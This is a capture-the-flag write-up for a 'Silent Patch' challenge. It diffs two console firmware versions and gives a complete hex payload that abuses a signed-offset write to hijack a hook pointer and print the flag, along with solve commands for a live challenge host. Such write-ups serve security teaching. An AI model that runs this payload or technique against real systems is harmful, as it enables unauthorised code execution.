# Silent Patch

문제 원문은 PROBLEM.md. 풀이/Writeup 은 여기에 정리.

## Writeup

### 1. The silent patch (1.3.0 -> 1.4.0)

Both images are non-PIE, statically linked, stripped x86-64. Diffing the
console code (kuna) shows two quiet changes around frames `0x22` SET and
`0x33` COMMIT.

**1.3.0 SET handler `sub_401a60`** (frame payload = `[int8 offset][uint8 len][data]`):

```asm
0x401a87  480fbe17        MOVSX RDX, byte ptr [RDI]      ; signed 8-bit offset
0x401a8f  488d541148      LEA   RDX, [RCX + RDX + 0x48]  ; RCX = 0x4a50e0
                                                            ; dest = 0x4a5128 + offset
```

There is no bounds check on the signed offset. It can be negative and reaches
globals *before* the parameter buffer, in particular the **post-commit hook
pointer at `0x4a50e0`** (initialized to `sub_401a30`, the "no hook" stub):

```
0x4a5128 + (-0x48) = 0x4a50e0      (-0x48 = 0xb8 as int8)
```

**1.3.0 COMMIT `sub_401c10`** unconditionally calls that pointer:

```asm
0x401c10  488b05c9340a00  MOV RAX, [0x4a50e0]
0x401c17  488d1512feffff  LEA RDX, [0x401a30]
0x401c1e  4839d0          CMP RAX, RDX
0x401c21  750d            JNZ 0x401c30
...
0x401c30  ffe0            JMP RAX
```

So a SET with offset `0xb8`, length 8, data `p64(target)` overwrites the hook,
and the next `0x33` frame jumps to `target`. `sub_401c40` is the built-in
maintenance/flag routine (`getenv("FLAG")`, else reads `/flag.txt` or
`flag.txt` and prints it). It has **zero direct xrefs in 1.3.0**, so the hook
was the only way to reach it. `0x44` in 1.3.0 only prints the banner.

**1.4.0** fixes exactly this:

```asm
0x401a52  0fb617          MOVZX EDX, byte ptr [RDI]   ; unsigned offset
0x401a67  84d2            TEST  DL, DL
0x401a69  0f88c9000000    JS    0x401b38             ; negative -> reject
0x401a6f  83c248          ADD   EDX, 0x48
0x401a79  0fb6d2          MOVZX EDX, DL               ; dest in [0x4a5128, 0x4a5227]
```

and the dispatch changed: `0x33` -> `sub_401c60` prints
`[relayos %04u] version` (no hook call), while the flag routine is exposed
directly as frame `0x44` (`sub_401c40`). The new error string is
`ERR: offset out of range` (1.4.0 `.rodata` 0x47c84b); it does not exist in
1.3.0, which confirms the patch.

### 2. Console protocol

The console does one `fread(stdin, 1, 0x10000)` and then walks the buffer.
Every frame is:

```
+------+------+--------+--------+-------------------+
| 0xAA | type | len_hi | len_lo | payload[len] ...  |
+------+------+--------+--------+-------------------+
```

- magic `0xAA`, then 1-byte type, then a **big-endian** 16-bit payload length
  (`data[i+2] << 8 | data[i+3]`; next frame starts at `i + 4 + len`).
- `0x11` PING -> `PONG`
- `0x22` SET  -> payload `[int8 offset][uint8 len][data]`, copies up to 16 bytes
  to `0x4a5128 + offset` (1.3.0)
- `0x33` COMMIT -> in 1.3.0 calls `[0x4a50e0]`
- `0x44` -> 1.3.0 banner / 1.4.0 admin_dump (`/flag.txt`)
- `0x55` -> stop

Note: because the program uses `fread(..., 0x10000)`, stdin must reach EOF (or
deliver 64 KiB) before the buffered frames are processed. The exploit therefore
sends the frames and performs a TCP half-close (`shutdown(SHUT_WR)`).

### 3. Exploit chain

```
SET  payload = b8 08 <p64(0x401c40)>   # offset -72 -> hook @0x4a50e0
COMMIT                                  # jmp [0x4a50e0] -> sub_401c40
EXIT                                    # optional clean stop
```

22 bytes total: `aa22000ab808401c400000000000aa330000aa550000`

`sub_401c40` prefers `FLAG` from the environment, otherwise opens `/flag.txt`.
On the live cabinet `/flag.txt` exists, so the hijacked COMMIT prints the real
flag. Locally (no `/flag.txt`) verification sets `FLAG=...` to prove control.

Verified locally:

```
$ ./verify.sh
== relayos-1.3.0 (vulnerable) ==
RelayOS 1.3.0 maintenance console. Send framed commands.
OK: parameter stored
LOCAL_MARKER_PWNED_25280

== relayos-1.4.0 (patched, same payload) ==
RelayOS 1.4.0 maintenance console. Send framed commands.
ERR: offset out of range
COMMIT ok: no post-commit hook configured

PASS: 1.3.0 executes the hijacked hook; 1.4.0 blocks the out-of-range SET.
```

### 4. Commands

```bash
# local (macOS/arm64 automatically uses the linux/amd64 Docker image)
python3 solve.py --local files/relayos-1.3.0 --env FLAG=LOCAL_MARKER
./verify.sh

# live cabinet (do not run from offline analysis agents; one session only)
python3 solve.py --remote ctf.schlisa.org 32561
```

`solve.py` is stdlib-only and also supports `--emit-payload FILE` to dump the
raw 22-byte frame stream.
